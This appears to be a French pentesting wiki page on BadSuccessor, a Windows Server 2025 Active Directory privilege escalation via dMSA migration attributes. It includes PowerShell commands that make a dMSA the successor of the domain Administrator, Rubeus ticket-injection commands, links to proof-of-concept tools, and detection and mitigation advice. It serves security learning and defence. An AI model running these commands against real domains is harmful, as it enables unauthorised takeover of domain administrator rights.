# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor : élévation de privilèges par abus de la migration déléguée des MSA

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Présentation

Les comptes de service gérés délégués (**dMSA**) sont les successeurs de nouvelle génération des **gMSA** , introduits dans Windows Server 2025.  Un processus de migration légitime permet aux administrateurs de remplacer un ancien compte (*old* ) (utilisateur, ordinateur ou compte de service) par un dMSA tout en conservant les autorisations de manière transparente.  Le processus est accessible au moyen d’applets de commande PowerShell telles que `Start-ADServiceAccountMigration` et `Complete-ADServiceAccountMigration` et repose sur deux attributs LDAP de l’**objet dMSA** :

* **`msDS-ManagedAccountPrecededByLink`** – *lien DN* vers le compte remplacé (ancien).
* **`msDS-DelegatedMSAState`**       – état de migration (`0` = aucun, `1` = en cours, `2` = *terminée*).<sup>[[1]](#references)</sup>

Si un attaquant peut créer **n’importe quel** dMSA dans une OU et modifier directement ces 2 attributs, LSASS et le KDC traiteront le dMSA comme le *successeur* du compte associé.  Lorsque l’attaquant s’authentifie ensuite en tant que dMSA, **il hérite de tous les privilèges du compte associé** – jusqu’à ceux d’**Administrateur du domaine** si le compte Administrateur est associé.<sup>[[1]](#references)</sup>

Cette technique a été baptisée **BadSuccessor** par Unit 42 en 2025. Microsoft lui a ensuite attribué l’identifiant **CVE-2025-53779** et a publié une mise à jour de sécurité en **août 2025**. Cette technique reste pertinente pour les environnements Windows Server 2025 non corrigés et pour l’examen des délégations dangereuses sur les OU.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

Sur les contrôleurs de domaine corrigés, une [migration dMSA à double sens](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) peut encore exposer un compte cible si l’attaquant peut également écrire dans ses attributs de migration. Cette attaque est plus limitée que l’attaque initiale visant une cible arbitraire.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Prérequis de l’attaque

1. Un compte qui est *autorisé* à créer des objets dans **une unité d’organisation (OU)** *et* qui dispose d’au moins l’une des autorisations suivantes :
   * `Create Child` → classe d’objet **`msDS-DelegatedManagedServiceAccount`**
   * `Create Child` → **`All Objects`** (création générique)
2. Connectivité réseau à LDAP et Kerberos (scénario standard avec jonction au domaine / attaque à distance).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Énumération des OU vulnérables

Unit 42 a publié un script auxiliaire PowerShell qui analyse les descripteurs de sécurité de chaque OU et met en évidence les ACE requises :<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

En coulisses, le script effectue une recherche LDAP paginée pour `(objectClass=organizationalUnit)` et vérifie chaque `nTSecurityDescriptor` à la recherche de

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (classe d’objet *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>Étapes d’exploitation

Une fois qu’une OU accessible en écriture est identifiée, il ne reste que 3 écritures LDAP à effectuer pour mener l’attaque à bien :<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Après la réplication, l’attaquant peut simplement se **connecter** en tant que `attacker_dMSA$` ou demander un TGT Kerberos : Windows créera le jeton du compte *remplacé* .<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Automatisation

Plusieurs PoC publics automatisent l’ensemble du processus, y compris la récupération du mot de passe et la gestion des tickets :

* Successeur de Sharp (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* Module NetExec – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### Post-exploitation

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Détection et recherche de menaces

Activez **l’audit des objets** sur les OU et surveillez les événements de sécurité Windows suivants :<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – Création de l’objet **dMSA**
* **5136** – Modification de **`msDS-ManagedAccountPrecededByLink`**
* **4662** – Modifications d’attributs spécifiques
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – Émission d’un TGT pour la dMSA

La corrélation de `4662` (modification d’attribut), `4741` (création d’un compte d’ordinateur/de service) et `4624` (connexion ultérieure) permet de repérer rapidement une activité BadSuccessor. Les solutions XDR telles que **XSIAM** proposent des requêtes prêtes à l’emploi (voir les références).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Atténuation

* Appliquez la mise à jour de sécurité de Microsoft pour **CVE-2025-53779** et vérifiez le niveau de correctif de chaque contrôleur de domaine Windows Server 2025.<sup>[[6]](#references)</sup>
* Appliquez le principe du **moindre privilège** : déléguez la gestion des *comptes de service* uniquement à des rôles de confiance.
* Supprimez `Create Child` / `msDS-DelegatedManagedServiceAccount` des OU qui n’en ont pas explicitement besoin.
* Surveillez les ID d’événement indiqués ci-dessus et déclenchez une alerte lorsque des identités *non-Tier-0* créent ou modifient des dMSA.

## <span class="translation-source-anchor" id="see-also"></span>Voir aussi


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [BadSuccessor : exploiter les dMSA pour élever ses privilèges dans Active Directory – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – Quand les bons comptes tournent mal : exploiter les comptes de service gérés délégués](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [PoC SharpSuccessor](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – Collection d’outils de test d’intrusion](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [Module BadSuccessor de NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Centre de réponse de sécurité Microsoft – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
